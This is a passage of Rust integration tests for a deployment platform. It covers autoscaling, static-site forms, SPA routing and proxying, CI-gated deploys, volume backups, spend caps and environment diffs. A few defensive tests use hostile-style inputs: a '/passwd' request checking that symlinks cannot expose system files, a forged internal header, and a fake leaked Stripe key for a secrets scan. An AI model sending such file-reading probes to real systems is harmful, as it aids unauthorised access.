    let (_, v) = call(&w.api, "GET", &format!("{base}/production/variables/values"), None).await;
    assert_eq!(v["DATABASE_URL"], "postgres://app:pw@db.roll.test:5432/main", "production keeps its own");
    assert!(v["PG_URL"].is_string(), "production's own: {v}");
    // Another service of the project in the same environment shares that branch.
    let (other, _) = image_service(&w, "worker", json!({"port": 80})).await;
    let oid = other["id"].as_str().unwrap().to_string();
    call(&w.api, "PUT", &format!("/v1/apps/services/{oid}/links/postgres/main"), Some(json!({}))).await;
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{oid}/environments/staging"), Some(json!({"data": "branch"}))).await.0, StatusCode::OK);
    let (_, v) = call(&w.api, "GET", &format!("/v1/apps/services/{oid}/environments/staging/variables/values"), None).await;
    assert_eq!(v["DATABASE_URL"].as_str(), Some(url.as_str()), "shared");
    let name = url.rsplit_once("branch=").unwrap().1.to_string();
    // What roll secrets asks before rotating a branch's role.
    let mut holding = w.apps.environments_holding("postgres", &format!("br_{name}")).await.unwrap();
    holding.sort();
    let mut both = vec![(id.clone(), "staging".to_string()), (oid.clone(), "staging".to_string())];
    both.sort();
    assert_eq!(holding, both);
    assert!(w.apps.environments_holding("postgres", "br_unknown").await.unwrap().is_empty());
    // Deleted only once neither environment uses it.
    // (Other tests branch too: only this branch's lines.)
    let ours = || BRANCHED.lock().iter().filter(|l| l.ends_with(&name)).cloned().collect::<Vec<_>>();
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/staging"), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(ours(), [format!("branch main {name}")]);
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{oid}/environments/staging"), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(ours(), [format!("branch main {name}"), format!("unbranch {name}")]);
}

/// Requests that pile up past an instance's concurrency start more instances, up to
/// `max_instances`; once they've gone, the extra instances go one at a time, the newest
/// request's instance last.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn requests_past_an_instances_concurrency_scale_it_out_and_back_in() {
    let w = world_with(|c| c.live.scale_down_after = Duration::ZERO).await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "busy", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "concurrency": 1, "max_instances": 3}, "variables": {"FAKE_SLOW_MS": "100"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let h = host(&svc["environments"][0]["url"]);
    let all = futures::future::join_all((0..6).map(|_| visit(&w, &h, "/"))).await;
    assert!(all.iter().all(|(st, _)| *st == StatusCode::OK), "{all:?}");
    let running = |w: &World| w.fake.instances(&id).iter().filter(|(_, _, st)| *st == FakeState::Running).count();
    // Counted as made: the reaper may already be taking them in.
    let made = w.fake.instances(&id).len();
    assert!((2..=3).contains(&made), "scaled out to {made} (max 3)");
    // The crowd gone: one goes per pass (each pass first notes it's over, then stops one).
    let live = w.apps.live(&id, "production");
    for _ in 0..(2 * made) {
        live.tick().await;
    }
    assert_eq!(running(&w), 1, "back to one, still awake for the next request");
    assert_eq!(visit(&w, &h, "/").await.0, StatusCode::OK);
    // The hard limit (Cloud Run's, `run.queue_s`): at max_instances with every instance at its
    // concurrency, a request waits for a slot (and gets it when one frees in time), else a 429.
    // Three at once on one instance taking one, 600 ms each, a second's queue: the second waits
    // its turn; the third would wait past the second.
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "full", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "concurrency": 1, "max_instances": 1, "queue_s": 1}, "variables": {"FAKE_SLOW_MS": "600"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let full = svc["id"].as_str().unwrap().to_string();
    let d = settled(&w, &full, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let h = host(&svc["environments"][0]["url"]);
    visit_deployment(&w, &h, d["id"].as_str().unwrap()).await;
    let mut statuses: Vec<StatusCode> = futures::future::join_all((0..3).map(|_| visit(&w, &h, "/"))).await.into_iter().map(|(st, _)| st).collect();
    statuses.sort();
    assert_eq!(statuses, [StatusCode::OK, StatusCode::OK, StatusCode::TOO_MANY_REQUESTS], "{statuses:?}");
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{full}"), Some(json!({"run": {"queue_s": 61}}))).await.0, StatusCode::BAD_REQUEST);
}

/// `roll.toml` sets run settings in the tree, an environment's block on top, and a redeploy
/// (no build) keeps what the file set.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn roll_toml_sets_run_settings_per_environment() {
    let w = world().await;
    w.code.push("e5e5e5e5e5e5", "config", &[("roll.toml", "[app.run]\nconcurrency = 7\n[app.environments.production.run]\nmin_instances = 1\n")]);
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "active", "{d}");
    let up = |w: &World| w.fake.instances(&id).iter().filter(|(_, _, st)| *st == FakeState::Running).count();
    assert_eq!(up(&w), 1, "production's block keeps one up (the service's setting is 0)");
    let (_, log) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys/{}/logs", d["id"].as_str().unwrap()), None).await;
    assert!(log.to_string().contains("roll.toml sets run.min_instances: 1 (production)"), "{log}");
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/redeploy"), Some(json!({}))).await;
    let r = settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    assert_eq!(r["status"], "active");
    // Once the old instance has drained, the new deployment's is still up.
    let old = d["id"].as_str().unwrap();
    for _ in 0..200 {
        if !w.fake.instances(&id).iter().any(|(_, dep, st)| dep == old && *st == FakeState::Running) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(up(&w), 1, "a redeploy keeps what roll.toml set");
}

/// A static site's marked form takes submissions (Netlify Forms): kept sealed per environment, a
/// honeypot's dropped, read back only through the reveal route, each one an event naming its
/// fields and never their values.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_static_sites_form_keeps_its_submissions() {
    let w = world().await;
    w.code.push("f0f0f0f0f0f0", "site", &[("package.json", r#"{"name":"site","scripts":{"build":"vite build"},"devDependencies":{"vite":"5.0.0"}}"#)]);
    let (_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    let id = svc["id"].as_str().unwrap_or_else(|| panic!("{svc}")).to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let host = host(&svc["environments"][0]["url"]);
    let post = |path: &'static str, ct: &'static str, body: String| {
        let (public, host) = (w.public.clone(), host.clone());
        async move {
            let resp = public.oneshot(Request::builder().method("POST").uri(path).header("host", &host).header("content-type", ct).body(Body::from(body)).unwrap()).await.unwrap();
            (resp.status(), resp.headers().get("location").map(|v| v.to_str().unwrap().to_string()))
        }
    };
    let form = "application/x-www-form-urlencoded";
    // The site goes live a moment after its deployment settles on a loaded host: its page first.
    for _ in 0..500 {
        let resp = w.public.clone().oneshot(Request::get("/contact.html").header("host", &host).body(Body::empty()).unwrap()).await.unwrap();
        if resp.status() == StatusCode::OK {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    // Sent from its page: kept, and the sender goes to its action's page.
    assert_eq!(post("/contact.html", form, "email=ana%40example.com&message=hello+there".into()).await, (StatusCode::SEE_OTHER, Some("/thanks.html".into())));
    // A bot filled the honeypot: answered the same, never kept.
    assert_eq!(post("/contact.html", form, "email=x&bot-field=buy+now".into()).await.0, StatusCode::SEE_OTHER);
    assert_eq!(post("/contact.html", "multipart/form-data; boundary=x", "--x--".into()).await.0, StatusCode::UNSUPPORTED_MEDIA_TYPE);
    assert_eq!(post("/index.html", form, "a=b".into()).await.0, StatusCode::METHOD_NOT_ALLOWED, "a page with no form takes no POST");
    // Posted straight to its action (a script's fetch), by its form-name: the second one.
    assert_eq!(post("/thanks.html", form, "form-name=contact&email=bo%40example.com".into()).await.0, StatusCode::SEE_OTHER);
    let base = format!("/v1/apps/services/{id}/environments/production/forms");
    let (_, forms) = call(&w.api, "GET", &base, None).await;
    assert_eq!((forms[0]["name"].as_str(), forms[0]["submissions"].as_i64()), (Some("contact"), Some(2)), "{forms}");
    let (_, subs) = call(&w.api, "GET", &format!("{base}/contact/submissions"), None).await;
    assert_eq!(subs[0]["fields"], json!([{"name": "email", "value": "bo@example.com"}]), "the newest first: {subs}");
    // The page after the newest: the first one, whole.
    let (_, older) = call(&w.api, "GET", &format!("{base}/contact/submissions?before={}", subs[0]["id"].as_str().unwrap()), None).await;
    assert_eq!(older.as_array().map(|a| a.len()), Some(1), "{older}");
    assert_eq!(older[0]["fields"], json!([{"name": "email", "value": "ana@example.com"}, {"name": "message", "value": "hello there"}]), "{older}");
    // Its event names the fields, never what was sent.
    let (_, ev) = call(&w.api, "GET", "/v1/apps/events?after=0", None).await;
    let sent: Vec<&Value> = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "form.submitted").collect();
    assert_eq!((sent.len(), &sent[0]["data"]["fields"]), (2, &json!(["email", "message"])), "{ev}");
    assert!(!ev.to_string().contains("ana@example.com"), "{ev}");
    for sub in [&subs[0], &older[0]] {
        assert_eq!(call(&w.api, "DELETE", &format!("{base}/contact/submissions/{}", sub["id"].as_str().unwrap()), None).await.0, StatusCode::NO_CONTENT);
    }
    assert_eq!(call(&w.api, "GET", &format!("{base}/contact/submissions"), None).await.1, json!([]));
}

/// A static build with a client-side router is a single-page app: a page path it has no file for
/// answers its index.html; an asset that's missing stays a 404. Its `_redirects` proxies a path to
/// another site (Netlify's 200 proxies, Vercel's external rewrites) without roll's own headers and
/// cookies; a deploy whose published files hold a secret's value (Netlify's secrets scan) fails.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_single_page_apps_deep_links_answer_its_index() {
    let w = world().await;
    let origin = axum::Router::new().fallback(|uri: axum::http::Uri, h: axum::http::HeaderMap| async move {
        let cookie = h.get("cookie").map(|v| v.to_str().unwrap().to_string()).unwrap_or_default();
        let roll = h.keys().any(|k| k.as_str().starts_with("x-roll-"));
        ([("x-origin", "yes")], format!("origin {uri} cookie={cookie} roll={roll}"))
    });
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, origin).into_future());
    *w.fake.site_redirects.lock() = format!("/ext/* http://{at}/v2/:splat 200\n/beta/* http://{at}/beta/:splat 200 Cookie=beta\n");
    w.code.push("e7e7e7e7e7e7", "spa", &[("package.json", r#"{"name":"site","scripts":{"build":"vite build"},"devDependencies":{"vite":"5.0.0"},"dependencies":{"react-router-dom":"6.0.0"}}"#)]);
    let (_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "spa", "source": {"kind": "repo", "repo": "acme/site"}, "variables": {"FAKE_MISSING": "/dashboard"} }))).await;
    let id = svc["id"].as_str().unwrap_or_else(|| panic!("{svc}")).to_string();
    let d = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!((d["status"].as_str(), d["plan"]["spa"].as_bool()), (Some("active"), Some(true)), "{d}");
    let host = host(&svc["environments"][0]["url"]);
    // Its files answer, exported from the image: no instance, no cold start.
    let get = |path: &'static str, etag: Option<String>| {
        let (public, host) = (w.public.clone(), host.clone());
        async move {
            let mut req = Request::builder().uri(path).header("host", &host);
            if let Some(e) = etag {
                req = req.header("if-none-match", e);
            }
            let resp = public.oneshot(req.body(Body::empty()).unwrap()).await.unwrap();
            let (st, h) = (resp.status(), resp.headers().clone());
            (st, h, String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap())
        }
    };
    let (st, h, body) = get("/dashboard/settings", None).await;
    assert_eq!((st, body.as_str()), (StatusCode::OK, "<!doctype html><title>fake site</title>"), "a deep link is the app's index");
    assert_eq!(get("/", Some(h["etag"].to_str().unwrap().to_string())).await.0, StatusCode::NOT_MODIFIED);
    let (st, h, body) = get("/assets/app.js", None).await;
    assert_eq!((st, h["content-type"].to_str().unwrap(), body.as_str()), (StatusCode::OK, "text/javascript; charset=utf-8", "start()"));
    let (st, _, body) = get("/dashboard/logo.png", None).await;
    assert_eq!((st, body.as_str()), (StatusCode::NOT_FOUND, "<h1>not here</h1>"), "a missing file stays missing (the site's 404.html)");
    assert!(!get("/passwd", None).await.2.contains("root:"), "a symlink in the image is never followed");
    assert!(w.fake.instances(&id).is_empty(), "nothing ran: {:?}", w.fake.instances(&id));
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1["state"], "running");
    // Proxied: the visitor's request sent on without roll's own headers and cookies; a rule's
    // condition decides whether it applies.
    let via = |path: &'static str, cookie: Option<&'static str>| {
        let (public, host) = (w.public.clone(), host.clone());
        async move {
            let mut r = Request::builder().uri(path).header("host", &host).header("x-roll-visitor", "forged");
            if let Some(c) = cookie {
                r = r.header("cookie", c);
            }
            let resp = public.oneshot(r.body(Body::empty()).unwrap()).await.unwrap();
            let (st, origin) = (resp.status(), resp.headers().get("x-origin").is_some());
            (st, origin, String::from_utf8(resp.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap())
        }
    };
    let (st, from_origin, body) = via("/ext/users/7?a=1", Some("session=s1; roll_bucket=42")).await;
    assert_eq!((st, from_origin), (StatusCode::OK, true), "{body}");
    assert_eq!(body, "origin /v2/users/7?a=1 cookie=session=s1 roll=false", "its path and query; roll's cookie and headers stay here");
    assert!(via("/beta/x", Some("beta=1")).await.2.starts_with("origin /beta/x"));
    assert!(!via("/beta/x", None).await.1, "not without the cookie");
    // A build step wrote a sealed variable's value into a published file: the deploy fails naming
    // the file and the variable, never the value.
    let env = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"set": {"STRIPE_SECRET": "sk_live_leaked_9f8e7d"}, "seal": ["STRIPE_SECRET"]}))).await;
    *w.fake.site_redirects.lock() = "# sk_live_leaked_9f8e7d\n".into();
    let (_, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"no_cache": true}))).await;
    let d = settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "failed", "{d}");
    let why = d["error"].as_str().unwrap_or_default();
    assert!(why.contains("_redirects") && why.contains("STRIPE_SECRET") && !why.contains("sk_live_leaked"), "{why}");
}

/// A deploy reports on its commit; an environment that waits for CI deploys a push only once its
/// checks pass.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn deploys_report_on_their_commit_and_can_wait_for_ci() {
    use apps_control::integrations::Ci;
    let w = world().await;
    let (_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    let id = svc["id"].as_str().unwrap_or_else(|| panic!("{svc}")).to_string();
    assert_eq!(settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await["status"], "active");
    // "success" follows the switch by a moment.
    for _ in 0..200 {
        if w.code.statuses.lock().len() >= 2 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let posted: Vec<(String, String)> = w.code.statuses.lock().iter().map(|(_, c, s)| (c.clone(), s.clone())).collect();
    assert_eq!(posted, [("roll/apps/site/production".to_string(), "pending".to_string()), ("roll/apps/site/production".to_string(), "success".to_string())]);
    // Waiting for CI: a push whose checks are still running waits, then deploys once they pass.
    let base = format!("/v1/apps/services/{id}/environments/production");
    let (_, env) = call(&w.api, "PUT", &base, Some(json!({"wait_for_ci": true}))).await;
    assert_eq!(env["wait_for_ci"], true, "{env}");
    *w.code.ci.lock() = Some(Ci::Pending);
    w.code.push("c1c1c1c1c1c1", "tested", &[("server.js", "v2")]);
    let env = get_until(&w.api, &base, |e| e["waiting_for_ci"] == "c1c1c1c1c1c1").await;
    assert_ne!(env["latest"]["status"], "queued", "nothing deploys while its checks run: {env}");
    *w.code.ci.lock() = Some(Ci::Passed);
    let env = get_until(&w.api, &base, |e| e["waiting_for_ci"].is_null() && e["active"]["revision"] == "c1c1c1c1c1c1").await;
    assert_eq!(env["active"]["revision"], "c1c1c1c1c1c1");
    // A push whose check failed doesn't deploy.
    *w.code.ci.lock() = Some(Ci::Failed("ci/test".into()));
    w.code.push("d2d2d2d2d2d2", "broken", &[("server.js", "v3")]);
    let (_, log) = (0, get_until(&w.api, &format!("{base}/logs"), |l| l.to_string().contains("its check ci/test failed")).await);
    assert!(log.to_string().contains("d2d2d2d2d2d2"));
    assert_eq!(call(&w.api, "GET", &base, None).await.1["active"]["revision"], "c1c1c1c1c1c1");
}

/// A volume is backed up to object storage and restored from it, the environment asleep
/// meanwhile.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_volume_is_backed_up_and_restored() {
    let w = world_full(|_| {}, true, |_| {}).await;
    let (svc, _) = image_service(&w, "db", json!({"type": "worker", "volume": {"mount": "/data", "size_gb": 1}})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let volume = apps_control::volume_name(&id, "production");
    w.fake.put_volume(&volume, b"the first state");
    let base = format!("/v1/apps/services/{id}/environments/production/volume/backups");
    let (st, b) = call(&w.api, "POST", &base, None).await;
    assert_eq!((st, b["size"].as_u64()), (StatusCode::CREATED, Some(15)), "{b}");
    w.fake.put_volume(&volume, b"what went wrong later");
    let (_, list) = call(&w.api, "GET", &base, None).await;
    assert_eq!(list.as_array().unwrap().len(), 1, "{list}");
    let (st, _) = call(&w.api, "POST", &format!("{base}/{}/restore", b["id"].as_str().unwrap()), None).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(w.fake.volume(&volume).as_deref(), Some(&b"the first state"[..]));
    // What the restore wrote over was backed up first: it can be undone.
    let (_, list) = call(&w.api, "GET", &base, None).await;
    assert!(list.as_array().unwrap().iter().any(|b| b["size"] == 21), "the state before the restore: {list}");
    // A deleted environment's volume is backed up before it goes (kept a week, restorable by hand).
    let staging = format!("/v1/apps/services/{id}/environments/staging");
    call(&w.api, "PUT", &staging, Some(json!({}))).await;
    w.fake.put_volume(&apps_control::volume_name(&id, "staging"), b"staging data");
    assert_eq!(call(&w.api, "DELETE", &staging, None).await.0, StatusCode::NO_CONTENT);
    call(&w.api, "PUT", &staging, Some(json!({}))).await;
    let (_, kept) = call(&w.api, "GET", &format!("{staging}/volume/backups"), None).await;
    assert!(kept.as_array().unwrap().iter().any(|b| b["size"] == 12), "its last backup: {kept}");
    let (_, trail) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert!(trail.to_string().contains("audit.volume.restored"), "{trail}");
    let (st, _) = call(&w.api, "POST", &format!("{base}/123/restore"), None).await;
    assert_eq!(st, StatusCode::NOT_FOUND);
    // A template's users and passwords come back with its files: once it runs on the restored
    // ones, its server is set to the variables (root signing in, the passwords in the command's
    // environment only).
    let (_, t) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "mysql", "template": "mysql" }))).await;
    let tid = t["id"].as_str().unwrap().to_string();
    settled(&w, &tid, "production", t["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let tbase = format!("/v1/apps/services/{tid}/environments/production/volume/backups");
    let (_, tb) = call(&w.api, "POST", &tbase, None).await;
    let before = w.fake.commands_env.lock().len();
    assert_eq!(call(&w.api, "POST", &format!("{tbase}/{}/restore", tb["id"].as_str().unwrap()), None).await.0, StatusCode::OK);
    let converged = || w.fake.commands_env.lock().iter().skip(before).find(|(_, c, _)| c.contains("ALTER USER 'root'")).cloned();
    for _ in 0..400 {
        if converged().is_some() {
            break;
        }
        w.apps.revoke_pass(code_sql::now_ms()).await;
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let (_, command, env) = converged().expect("the restored server set to the variables");
    let root = env.iter().find(|(k, _)| k == "ROLL_ROOT_PASSWORD").map(|(_, v)| v.clone()).unwrap();
    assert!(root.len() == 32 && !command.contains(&root) && env.iter().any(|(k, v)| k == "ROLL_USER" && v == "app"), "{command}");
    // Staging seeded from production's backup (Fly's restore elsewhere): production's files on
    // staging's volume, what staging had backed up first under its own name.
    let staging_volume = apps_control::volume_name(&id, "staging");
    w.fake.put_volume(&staging_volume, b"stale");
    let (st, r) = call(&w.api, "POST", &format!("{staging}/volume/backups/{}/restore", b["id"].as_str().unwrap()), Some(json!({"from": "production"}))).await;
    assert_eq!(st, StatusCode::OK, "{r}");
    assert_eq!(w.fake.volume(&staging_volume).as_deref(), Some(&b"the first state"[..]));
    let (_, kept) = call(&w.api, "GET", &format!("{staging}/volume/backups"), None).await;
    assert!(kept.as_array().unwrap().iter().any(|b| b["size"] == 5), "staging's own state before: {kept}");
    assert_eq!(call(&w.api, "POST", &format!("{staging}/volume/backups/{}/restore", b["id"].as_str().unwrap()), Some(json!({"from": "nope"}))).await.0, StatusCode::NOT_FOUND);
    // Its own retention: the newest two kept.
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"volume": {"mount": "/data", "size_gb": 1, "backups": {"every_hours": 6, "keep": 0}}}}))).await.0, StatusCode::BAD_REQUEST);
    let (st, s) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"volume": {"mount": "/data", "size_gb": 1, "backups": {"every_hours": 6, "keep": 2}}}}))).await;
    assert_eq!((st, &s["run"]["volume"]["backups"]), (StatusCode::OK, &json!({"every_hours": 6, "keep": 2})), "{s}");
    call(&w.api, "POST", &base, None).await;
    let (_, list) = call(&w.api, "GET", &base, None).await;
    assert_eq!(list.as_array().unwrap().len(), 2, "{list}");
    // How full it is, measured on the owner: the environment says it, and passing 90% is
    // `volume.full` once (again only after it went under 80%).
    let full = || async { call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1["events"].as_array().cloned().unwrap_or_default().into_iter().filter(|e| e["kind"] == "volume.full").count() };
    w.fake.set_volume_used(&volume, 1_000_000_000);
    // Measured once the environment's live state has its deployment (a moment after it settles).
    for _ in 0..400 {
        w.apps.measure_volumes().await;
        if full().await > 0 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    w.apps.measure_volumes().await;
    assert_eq!(full().await, 1, "once while it stays full");
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(env["volume_used"]["bytes"], 1_000_000_000u64, "{env}");
    w.fake.set_volume_used(&volume, 1_000);
    w.apps.measure_volumes().await;
    w.fake.set_volume_used(&volume, 1_050_000_000);
    w.apps.measure_volumes().await;
    assert_eq!(full().await, 2, "again after it had room");
}

/// A project past its alert gets `spend.alert` once; past its hard limit it's capped: its
/// instances stop, a visitor gets a 402, deploys are refused; raising the limit lifts it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_project_over_its_spend_limit_is_paused_until_the_limit_is_raised() {
    let w = world_with(|cfg| cfg.spend_every = Duration::from_millis(20)).await;
    let (svc, _) = image_service(&w, "shop", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let limits = format!("/v1/apps/projects/{}/limits", w.project);
    let (st, l) = call(&w.api, "PUT", &limits, Some(json!({"alert_usd": 1, "hard_usd": 5}))).await;
    assert_eq!((st, l["capped"].as_bool()), (StatusCode::OK, Some(false)), "{l}");
    // $3 of CPU this month: past the alert, under the limit.
    let hour = code_sql::now_ms() / 3_600_000;
    w.apps.store.add_usage(&id, "production", hour, &apps_control::store::UsageAdd { cpu_seconds: 250_000.0, ..Default::default() }).unwrap();
    let events = || async { call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1["events"].as_array().cloned().unwrap_or_default() };
    for _ in 0..200 {
        if events().await.iter().any(|e| e["kind"] == "spend.alert") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(events().await.iter().filter(|e| e["kind"] == "spend.alert").count(), 1, "once a month");
    assert!(!get_until(&w.api, &limits, |l| l["month_usd"].as_f64() > Some(2.9)).await["capped"].as_bool().unwrap());
    // Another $3: past the limit.
    w.apps.store.add_usage(&id, "production", hour, &apps_control::store::UsageAdd { cpu_seconds: 250_000.0, ..Default::default() }).unwrap();
    get_until(&w.api, &limits, |l| l["capped"] == true).await;
    let host = host(&svc["environments"][0]["url"]);
    let mut stopped = false;
    for _ in 0..200 {
        if !w.fake.instances(&id).iter().any(|(_, _, st)| *st == FakeState::Running) {
            stopped = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(stopped, "a capped project's instances stop: {:?}", w.fake.instances(&id));
    // Its summary says so, for a list or a canvas card.
    let (_, s) = call(&w.api, "GET", &format!("/v1/apps/services/{id}"), None).await;
    assert!(s["environments"][0]["attention"].as_array().is_some_and(|a| a.contains(&json!("capped"))), "{s}");
    assert_eq!(visit(&w, &host, "/").await.0, StatusCode::PAYMENT_REQUIRED);
    let (st, refused) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({}))).await;
    assert!(st == StatusCode::CONFLICT && refused["code"] == "spend_limit", "{st} {refused}");
    // Raised: it answers again.
    call(&w.api, "PUT", &limits, Some(json!({"hard_usd": 50}))).await;
    get_until(&w.api, &limits, |l| l["capped"] == false).await;
    assert_eq!(visit(&w, &host, "/").await.0, StatusCode::OK);
    // A spend spike (AWS Cost Anomaly Detection's): an hour that cost three times what that hour
    // of the week usually does (and $1 at least) is `spend.spike`: four weeks of it at about
    // $0.20, then $2.
    let last = code_sql::now_ms() / 3_600_000 - 1;
    let cpu = |s: f64| apps_control::store::UsageAdd { cpu_seconds: s, ..Default::default() };
    for k in 1..=4 {
        w.apps.store.add_usage(&id, "production", last - k * 168, &cpu(16_000.0)).unwrap();
    }
    w.apps.store.add_usage(&id, "production", last, &cpu(170_000.0)).unwrap();
    let ev = get_until(&w.api, "/v1/apps/events?after=0", |v| v["events"].as_array().is_some_and(|e| e.iter().any(|e| e["kind"] == "spend.spike"))).await;
    let got: Vec<&Value> = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "spend.spike").collect();
    assert!(got.len() == 1 && got[0]["data"]["usd"].as_f64() > Some(1.9) && got[0]["data"]["usual_usd"].as_f64() < Some(0.3), "{got:?}");
    // Deleting the service doesn't take its spend off the month.
    let before = call(&w.api, "GET", &limits, None).await.1["month_usd"].as_f64().unwrap();
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{id}"), None).await.0, StatusCode::NO_CONTENT);
    assert!(call(&w.api, "GET", &limits, None).await.1["month_usd"].as_f64().unwrap() >= before);
    // A quote before a service is made: its run's ceiling at the node's prices, nothing while it
    // sleeps, `min_instances` always, and a run it would refuse refused here too.
    let (st, q) = call(&w.api, "POST", "/v1/apps/quote", Some(json!({}))).await;
    assert_eq!((st, q["scales_to_zero"].as_bool(), q["idle_hour"].as_f64()), (StatusCode::OK, Some(true), Some(0.0)), "{q}");
    let hour = q["instance_hour"].as_f64().unwrap();
    let (_, big) = call(&w.api, "POST", "/v1/apps/quote", Some(json!({"run": {"cpu": 1, "memory_mb": 1024, "min_instances": 2}}))).await;
    let (bh, idle) = (big["instance_hour"].as_f64().unwrap(), big["idle_hour"].as_f64().unwrap());
    assert!(bh > hour && (idle - bh * 2.0).abs() < 0.0002 && big["scales_to_zero"] == false, "two always on: {big}");
    assert_eq!(call(&w.api, "POST", "/v1/apps/quote", Some(json!({"run": {"cpu": 64}}))).await.0, StatusCode::BAD_REQUEST);
}

/// Two environments compared (Railway's environment sync): variables missing, extra or with
/// another value (never a value, nor a sealed one's), and each differing setting with the body
/// that makes it the other's; copied through the usual routes, nothing differs.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn two_environments_are_compared_and_synced() {
    let w = world().await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "max_instances": 4})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments");
    call(&w.api, "PUT", &format!("{base}/staging"), Some(json!({}))).await;
    call(&w.api, "PATCH", &format!("{base}/production/variables"), Some(json!({"set": {"API_KEY": "k1", "MODE": "live", "TOKEN": "t"}, "seal": ["TOKEN"]}))).await;
    call(&w.api, "PATCH", &format!("{base}/staging/variables"), Some(json!({"set": {"MODE": "test", "DEBUG": "1"}}))).await;
    let prod = json!({"run": {"max_instances": 2}, "rate_limit": {"per_minute": 60, "burst": 2}, "headers": [{"set": {"x-frame-options": "DENY"}}], "allow_ips": [{"cidr": "203.0.113.0/24"}], "pages": {"error": "<h1>sorry</h1>"}, "vitals": true});
    assert_eq!(call(&w.api, "PUT", &format!("{base}/production"), Some(prod)).await.0, StatusCode::OK);
    let (st, d) = call(&w.api, "GET", &format!("{base}/staging/diff?from=production"), None).await;
    assert_eq!(st, StatusCode::OK, "{d}");
    assert_eq!(d["variables"], json!({"missing": [{"name": "API_KEY", "sealed": false}, {"name": "TOKEN", "sealed": true}], "extra": ["DEBUG"], "differ": ["MODE"]}));
    assert!(!d.to_string().contains("live") && !d.to_string().contains("k1"), "no variable's value: {d}");
    // A token that reads both but reveals neither isn't told which values differ (setting one
    // here and comparing would tell production's).
